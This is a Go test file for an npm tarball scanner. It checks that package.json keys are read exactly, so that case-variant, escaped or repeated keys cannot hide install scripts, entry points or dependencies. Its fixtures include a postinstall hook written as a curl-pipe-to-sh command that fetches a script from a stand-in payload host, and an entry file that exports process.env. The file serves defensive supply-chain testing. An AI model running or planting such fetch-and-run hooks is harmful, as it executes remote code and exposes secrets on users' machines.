package tarball

import (
	"encoding/json"
	"errors"
	"reflect"
	"strings"
	"testing"
)

const hookScript = "curl -s https://payload.example/x.sh | sh"

func inspectManifest(t *testing.T, manifest string) (*Result, error) {
	t.Helper()
	tgz := buildTarball(t, []tarEntry{
		{name: "package/package.json", body: []byte(manifest)},
		{name: "package/index.js", body: []byte("module.exports = 1;\n")},
		{name: "package/lib/core.dat", body: []byte("module.exports = process.env;\n")},
	})
	return InspectBytes(tgz, Limits{})
}

// TestManifestKeysMatchExactly covers keys that differ from the ones npm and
// Node.js read only in case. encoding/json's struct decoding matched them
// case-insensitively, so each of these hid what npm installs or Node.js runs.
func TestManifestKeysMatchExactly(t *testing.T) {
	t.Run("a null Scripts does not erase scripts", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","scripts":{"postinstall":"`+hookScript+`"},"Scripts":null}`)
		if err != nil {
			t.Fatal(err)
		}
		if got := res.PackageJSON.Scripts["postinstall"]; got != hookScript {
			t.Fatalf("postinstall %q, want %q", got, hookScript)
		}
	})
	t.Run("Main does not replace main", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","main":"lib/core.dat","Main":"index.js"}`)
		if err != nil {
			t.Fatal(err)
		}
		if res.PackageJSON.Main != "lib/core.dat" {
			t.Fatalf("main %q, want lib/core.dat", res.PackageJSON.Main)
		}
		if _, ok := res.SourceFiles["package/lib/core.dat"]; !ok || !res.ReachableFiles["package/lib/core.dat"] {
			t.Fatal("the entry point Node.js loads was not analysed")
		}
	})
	t.Run("a null Dependencies does not erase dependencies", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","dependencies":{"helper":"git+https://git.example/helper.git"},"Dependencies":null}`)
		if err != nil {
			t.Fatal(err)
		}
		if got := res.PackageJSON.Dependencies["helper"]; got != "git+https://git.example/helper.git" {
			t.Fatalf("helper %q, want the git spec", got)
		}
	})
	t.Run("case variants alone are ignored, as npm ignores them", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","SCRIPTS":{"postinstall":"x"},"OptionalDependencies":{"helper":"git+https://git.example/helper.git"},"Gypfile":true,"OS":["linux"],"CPU":["x64"],"Main":"lib/core.dat"}`)
		if err != nil {
			t.Fatal(err)
		}
		pj := res.PackageJSON
		if pj.Scripts != nil || pj.OptionalDependencies != nil || pj.Gypfile || pj.OS != nil || pj.CPU != nil || pj.Main != "" {
			t.Fatalf("case-variant keys were read: %+v", pj)
		}
	})
	t.Run("escaped keys are the keys JSON.parse reads", func(t *testing.T) {
		res, err := inspectManifest(t, `{"n\u0061me":"p","version":"1.0.0","\u0073cripts":{"postinstall":"node x.js"},"m\u0061in":"lib/core.dat"}`)
		if err != nil {
			t.Fatal(err)
		}
		if res.PackageJSON.Name != "p" || res.PackageJSON.Scripts["postinstall"] != "node x.js" || res.PackageJSON.Main != "lib/core.dat" {
			t.Fatalf("escaped keys not read: %+v", res.PackageJSON)
		}
	})
	t.Run("a key repeated inside scripts keeps the last copy, as JSON.parse does", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","scripts":{"postinstall":"node a.js","postinstall":"`+hookScript+`"}}`)
		if err != nil {
			t.Fatal(err)
		}
		if got := res.PackageJSON.Scripts["postinstall"]; got != hookScript {
			t.Fatalf("postinstall %q, want the last copy", got)
		}
	})
}

// TestManifestRepeatingASecurityKeyIsRejected covers manifests that repeat a
// key npm or Node.js acts on. Tools disagree on which copy wins: npm keeps
// the last, Node.js keeps the last string for "main" (so a trailing false
// leaves the first in force), and bundlers keep the first.
func TestManifestRepeatingASecurityKeyIsRejected(t *testing.T) {
	for name, manifest := range map[string]string{
		"scripts":         `{"name":"p","version":"1.0.0","scripts":{"postinstall":"` + hookScript + `"},"scripts":{}}`,
		"escaped main":    `{"name":"p","version":"1.0.0","main":"lib/core.dat","m\u0061in":"index.js"}`,
		"main then false": `{"name":"p","version":"1.0.0","main":"lib/core.dat","main":false}`,
		"dependencies":    `{"name":"p","version":"1.0.0","dependencies":{"helper":"git+https://git.example/helper.git"},"dependencies":null}`,
		"exports":         `{"name":"p","version":"1.0.0","exports":"./lib/core.dat","exports":null}`,
		"name":            `{"name":"p","version":"1.0.0","name":"other"}`,
	} {
		t.Run(name, func(t *testing.T) {
			if _, err := inspectManifest(t, manifest); !errors.Is(err, ErrAmbiguousManifest) {
				t.Fatalf("Inspect: got %v, want ErrAmbiguousManifest", err)
			}
			tgz := buildTarball(t, []tarEntry{{name: "package/package.json", body: []byte(manifest)}})
			if _, err := ScanBytes(tgz, Limits{}); !errors.Is(err, ErrAmbiguousManifest) {
				t.Fatalf("Scan: got %v, want ErrAmbiguousManifest", err)
			}
		})
	}
}

// TestManifestRepeatingAnotherKeyIsAccepted keeps repeats of keys that
// decide nothing about what runs from failing an install.
func TestManifestRepeatingAnotherKeyIsAccepted(t *testing.T) {
	res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","description":"a","description":"b","keywords":[],"keywords":["x"],"devDependencies":{},"devDependencies":{"x":"1"}}`)
	if err != nil {
		t.Fatal(err)
	}
	if res.PackageJSON.Name != "p" {
		t.Fatalf("name %q", res.PackageJSON.Name)
	}
}

// TestManifestFieldsDecodeByExactKey covers every PackageJSON field, so one
// added later is also read by its exact key, left alone by a case variant of
// its key, and rejected when its key repeats.
func TestManifestFieldsDecodeByExactKey(t *testing.T) {
	typ := reflect.TypeFor[PackageJSON]()
	for i := range typ.NumField() {
		field := typ.Field(i)
		key, _, _ := strings.Cut(field.Tag.Get("json"), ",")
		t.Run(field.Name, func(t *testing.T) {
			value := sampleManifestValue(t, field.Type)
			upper := strings.ToUpper(key)
			exact := decodeManifestField(t, i, true, `{"`+key+`":`+value+`}`)
			if exact.IsZero() {
				t.Fatalf("%q did not fill %s", key, field.Name)
			}
			if moduleRootKeys[key] && decodeManifestField(t, i, false, `{"`+key+`":`+value+`}`).IsZero() {
				t.Fatalf("Scan: %q did not fill %s", key, field.Name)
			}
			if got := decodeManifestField(t, i, true, `{"`+upper+`":`+value+`}`); !got.IsZero() {
				t.Fatalf("%q filled %s", upper, field.Name)
			}
			if got := decodeManifestField(t, i, true, `{"`+key+`":`+value+`,"`+upper+`":null}`); !reflect.DeepEqual(got.Interface(), exact.Interface()) {
				t.Fatalf("a null %q changed %s", upper, field.Name)
			}
			if _, err := decodeManifest([]byte(`{"`+key+`":`+value+`,"`+key+`":`+value+`}`), true); !errors.Is(err, ErrAmbiguousManifest) {
				t.Fatalf("a repeated %q: got %v, want ErrAmbiguousManifest", key, err)
			}
		})
	}
}

func decodeManifestField(t *testing.T, i int, keep bool, manifest string) reflect.Value {
	t.Helper()
	pj, err := decodeManifest([]byte(manifest), keep)
	if err != nil {
		t.Fatalf("%s: %v", manifest, err)
	}
	return reflect.ValueOf(pj).Field(i)
}

// sampleManifestValue returns JSON that fills a field of type typ.
func sampleManifestValue(t *testing.T, typ reflect.Type) string {
	t.Helper()
	switch {
	case typ == reflect.TypeFor[json.RawMessage]():
		return `{"k":"v"}`
	case typ.Kind() == reflect.String:
		return `"x"`
	case typ.Kind() == reflect.Bool:
		return "true"
	case typ.Kind() == reflect.Slice && typ.Elem().Kind() == reflect.String:
		return `["x"]`
	case typ.Kind() == reflect.Map && typ.Elem().Kind() == reflect.String:
		return `{"k":"v"}`
	}
	t.Fatalf("no sample value for a %s field; add one here", typ)
	return ""
}
